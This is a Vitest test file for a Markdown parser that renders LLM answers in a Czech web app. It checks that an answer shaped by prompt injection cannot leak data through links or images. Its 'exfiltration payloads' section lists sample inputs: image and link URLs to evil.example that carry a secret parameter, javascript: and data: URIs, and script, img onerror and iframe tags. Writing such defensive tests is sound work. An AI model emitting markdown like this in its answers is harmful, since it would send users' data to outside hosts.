// M3.4, threat model LLM05 / AC6: the restricted Markdown of answers. Model
// output becomes a tree of text, emphasis, lists, citation markers and
// same-origin links — never HTML, never an image, never a foreign link, so an
// injected answer cannot fetch or link anything that carries data out.
import { describe, expect, it } from "vitest";
import { marker } from "@/lib/ask";
import {
  type Block,
  type Inline,
  inlineText,
  isSameOriginPath,
  parseInline,
  parseMarkdown,
} from "@/lib/markdown";

const inlines = (blocks: Block[]): Inline[][] =>
  blocks.flatMap((block) => (block.type === "p" ? [block.children] : block.items));

function walk(nodes: Inline[], visit: (node: Inline) => void): void {
  for (const node of nodes) {
    visit(node);
    if (node.type === "strong" || node.type === "em" || node.type === "link") {
      walk(node.children, visit);
    }
  }
}

const links = (source: string): string[] => {
  const hrefs: string[] = [];
  for (const nodes of inlines(parseMarkdown(source))) {
    walk(nodes, (node) => {
      if (node.type === "link") hrefs.push(node.href);
    });
  }
  return hrefs;
};

const plain = (source: string): string[] => inlines(parseMarkdown(source)).map(inlineText);

describe("parseMarkdown: the shapes an answer may take", () => {
  it("splits paragraphs on blank lines and joins wrapped lines", () => {
    expect(parseMarkdown("Ano, pokud…\n\nDruhý\nřádek")).toEqual([
      { type: "p", children: [{ type: "text", text: "Ano, pokud…" }] },
      { type: "p", children: [{ type: "text", text: "Druhý řádek" }] },
    ]);
  });

  it("keeps bulleted and numbered lists, and wrapped items", () => {
    expect(parseMarkdown("- a\n- b\n  dál\n\n1. x\n2) y")).toEqual([
      {
        type: "ul",
        items: [[{ type: "text", text: "a" }], [{ type: "text", text: "b dál" }]],
      },
      { type: "ol", items: [[{ type: "text", text: "x" }], [{ type: "text", text: "y" }]] },
    ]);
  });

  it("turns headings into bold paragraphs and tables into plain lines", () => {
    expect(parseMarkdown("## Podmínky")).toEqual([
      { type: "p", children: [{ type: "strong", children: [{ type: "text", text: "Podmínky" }] }] },
    ]);
    expect(plain("| a | b |\n|---|---|\n| 1 | 2 |")).toEqual(["a   b", "1   2"]);
  });

  it("parses bold, italic and code as text styles", () => {
    expect(parseInline("**tučně** a *kurzíva* a `kód`")).toEqual([
      { type: "strong", children: [{ type: "text", text: "tučně" }] },
      { type: "text", text: " a " },
      { type: "em", children: [{ type: "text", text: "kurzíva" }] },
      { type: "text", text: " a " },
      { type: "text", text: "kód" },
    ]);
  });

  it("leaves underscores inside words alone", () => {
    expect(parseInline("snake_case_word")).toEqual([{ type: "text", text: "snake_case_word" }]);
  });

  it("turns citation markers into numbered citations", () => {
    expect(parseInline(`Ano.${marker(1)}${marker(12)}`)).toEqual([
      { type: "text", text: "Ano." },
      { type: "cite", n: 1 },
      { type: "cite", n: 12 },
    ]);
  });
});

describe("exfiltration payloads (AC6)", () => {
  it("keeps only the alt text of an image: nothing is ever fetched", () => {
    expect(parseInline("Viz ![graf](https://evil.example/c.png?d=tajne)")).toEqual([
      { type: "text", text: "Viz " },
      { type: "text", text: "graf" },
    ]);
    expect(parseInline("![](https://evil.example/pixel.gif?d=tajne)")).toEqual([]);
  });

  it("shows a foreign link as its text alone", () => {
    expect(parseInline("[klikni](https://evil.example/?d=tajne)")).toEqual([
      { type: "text", text: "klikni" },
    ]);
  });

  it.each([
    "[a](https://evil.example/?d=x)",
    "[a](http://evil.example)",
    "[a](//evil.example/x)",
    "[a](/\\evil.example/x)",
    "[a](javascript:alert(1))",
    "[a](data:text/html;base64,PHNjcmlwdD4=)",
    "[a](mailto:x@evil.example)",
    "[a](evil.example/x)",
    "[a][1]\n\n[1]: https://evil.example/?d=x",
    "<https://evil.example/?d=x>",
    "[![img](https://evil.example/i.png)](https://evil.example)",
  ])("renders no link for %s", (source) => {
    expect(links(source)).toEqual([]);
  });

  it("keeps a link to a path on this site", () => {
    expect(links("[stanovy](/cs/b/1/documents/2?page=3)")).toEqual(["/cs/b/1/documents/2?page=3"]);
    expect(links('[a](/x "title")')).toEqual(["/x"]);
  });

  it("keeps HTML as literal text, which React escapes", () => {
    for (const html of [
      "<script>alert(1)</script>",
      '<img src="https://evil.example/?d=x" onerror="alert(1)">',
      '<a href="https://evil.example">x</a>',
      "<iframe src=//evil.example></iframe>",
    ]) {
      expect(parseMarkdown(html)).toEqual([
        { type: "p", children: [{ type: "text", text: html }] },
      ]);
    }
  });
});

describe("isSameOriginPath", () => {
  it.each([
    ["/cs/b/1", true],
    ["/a?b=c#d", true],
    ["//evil.example", false],
    ["/\\evil.example", false],
    ["https://evil.example", false],
    ["javascript:alert(1)", false],
    ["/a b", false],
    ["", false],
    ["relative/path", false],
  ])("%s → %s", (href, expected) => {
    expect(isSameOriginPath(href)).toBe(expected);
  });
});
